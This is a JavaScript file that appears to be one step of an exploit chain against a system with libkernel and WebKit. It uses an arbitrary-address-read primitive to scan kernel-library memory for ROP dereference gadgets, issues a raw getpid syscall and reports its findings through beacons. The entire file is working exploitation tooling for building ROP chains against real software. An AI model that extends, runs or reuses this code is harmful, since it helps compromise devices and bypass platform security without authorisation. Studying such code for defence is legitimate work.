// errno-fix step 1 (zero-risk, v2): locate a DEREF gadget in libkernel via the AAR.
// Want `mov eax,[rdi]; ret` (8B 07 C3) to read *errno inside the ROP (forward &errno->rdi).
// v1 died mid-scan (unmapped gaps / too many AAR round-trips). v2: bounded, per-chunk
// progress beacons, consecutive-fail early stop, whole body wrapped so no error is lost.
// Read-only AAR + one getpid. Cannot panic. Back up payload.js to a UNIQUE name first.

const SYS_GETPID = 0x14;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_run() {
  return [poc_syscall(SYS_GETPID, [])];
}

const PATTERNS = [
  { name: 'mov_eax_rdi', bytes: [0x8b, 0x07, 0xc3] }, // preferred: mov eax,[rdi]; ret
  { name: 'mov_rax_rdi', bytes: [0x48, 0x8b, 0x07, 0xc3] }, // mov rax,[rdi]; ret
  { name: 'mov_eax_rax', bytes: [0x8b, 0x00, 0xc3] },
  { name: 'mov_rax_rax', bytes: [0x48, 0x8b, 0x00, 0xc3] },
];

function match_at(buf, i, pat) {
  for (let k = 0; k < pat.length; k++) if (buf[i + k] !== pat[k]) return false;
  return true;
}

function poc_main() {
  try {
    if (typeof OFFSETS === 'undefined' || !native_context) {
      beacon('DRF', 'no OFFSETS/context'); flush_beacons(); return;
    }
    const lk = native_context.targets.errno_fn - OFFSETS.lk_errno;
    beacon('DRF', `lk_base=0x${lk.toString(16)}`);
    flush_beacons();

    const CHUNK = 0x10000; // max single AAR read
    const NCHUNK = 8; // 8 x 64KiB = 512 KiB; keep it small & fast
    const OVL = 3;
    const found = {};
    for (const p of PATTERNS) found[p.name] = [];
    let consecFail = 0;

    for (let c = 0; c < NCHUNK; c++) {
      const base = lk + c * (CHUNK - OVL);
      let buf = null;
      try {
        buf = read_memory(base, CHUNK, 'DRF');
      } catch (e) {
        consecFail++;
        beacon('DRF', `chunk ${c} @0x${base.toString(16)} READ-FAIL ${String((e && e.message) || e).slice(0, 40)}`);
        flush_beacons();
        if (consecFail >= 3) { beacon('DRF', 'stop: 3 consecutive read-fails'); flush_beacons(); break; }
        continue;
      }
      consecFail = 0;
      let hitsThisChunk = 0;
      for (let i = 0; i + 4 <= CHUNK; i++) {
        for (const p of PATTERNS) {
          if (found[p.name].length < 4 && match_at(buf, i, p.bytes)) {
            found[p.name].push(base + i);
            hitsThisChunk++;
          }
        }
      }
      beacon('DRF', `chunk ${c} @0x${base.toString(16)} ok hits=${hitsThisChunk}`);
      flush_beacons();
    }

    for (const p of PATTERNS) {
      const hits = found[p.name].map((a) => '0x' + a.toString(16)).join(',');
      beacon('DRF', `${p.name}: ${found[p.name].length ? hits : 'none'}`);
    }
    const best = found['mov_eax_rdi'][0] || found['mov_rax_rdi'][0] || found['mov_eax_rax'][0] || found['mov_rax_rax'][0];
    beacon('DRF', best ? `VERDICT deref gadget at 0x${best.toString(16)} (type ${found['mov_eax_rdi'][0] ? 'eax_rdi' : found['mov_rax_rdi'][0] ? 'rax_rdi' : 'rax/eax_rax'}) — errno capture buildable` : 'VERDICT none in 512KiB — widen or scan WebKit');
    flush_beacons();
  } catch (e) {
    beacon('DRF', `poc_main EXC: ${String((e && e.message) || e).slice(0, 80)}`);
    flush_beacons();
  }
}
